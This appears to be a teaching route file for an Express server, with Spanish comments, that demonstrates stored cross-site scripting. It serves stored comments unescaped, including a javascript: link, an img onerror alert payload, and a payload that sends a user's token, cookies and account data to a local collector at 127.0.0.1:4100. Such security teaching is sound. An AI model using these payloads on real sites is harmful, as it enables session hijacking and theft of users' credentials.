// Casos 1 y 2. Comentarios que han escrito los usuarios.
//
// Tres son normales y uno lo ha escrito Malo. El servidor los guarda y los
// devuelve tal cual: el ataque se decide al PINTARLOS, en el cliente.
import { Router } from "express";

export const rutasXss = Router();

const COMENTARIOS = [
  { id: 1, autor: "Eva", web: "https://example.com", texto: "Me ha gustado <b>mucho</b>." },
  { id: 2, autor: "Luis", web: "https://example.org", texto: "Si a < b, entonces b > a." },
  {
    id: 3,
    autor: "Malo",
    // Un "enlace" que en realidad es código
    web: "javascript:alert('Código de Malo, dentro de ' + location.origin)",
    // La imagen no existe, así que falla y se ejecuta su onerror.
    // Un <script> insertado así no se ejecutaría: por eso se usa onerror.
    texto: `Gran libro <img src="x" onerror="alert('Código de Malo, en la sesión de quien lee esto')">`,
  },
];

rutasXss.get("/comentarios", (req, res) => res.json(COMENTARIOS));

// Caso 2. El mismo ataque, pero en vez de un alert se lleva la sesión.
// Esto es lo que el atacante escribe en el onerror:
const ROBO = `
  fetch('/api/yo')
    .then((r) => r.text())
    .then((datos) => {
      const botin = new URLSearchParams({
        token: localStorage.getItem('token'),
        cookies: document.cookie,
        datos: datos
      });
      new Image().src = 'http://127.0.0.1:4100/robo?' + botin;
    })
`;

rutasXss.get("/comentario-ladron", (req, res) =>
  res.json({ autor: "Malo", texto: `Gran libro <img src="x" onerror="${ROBO}">` })
);
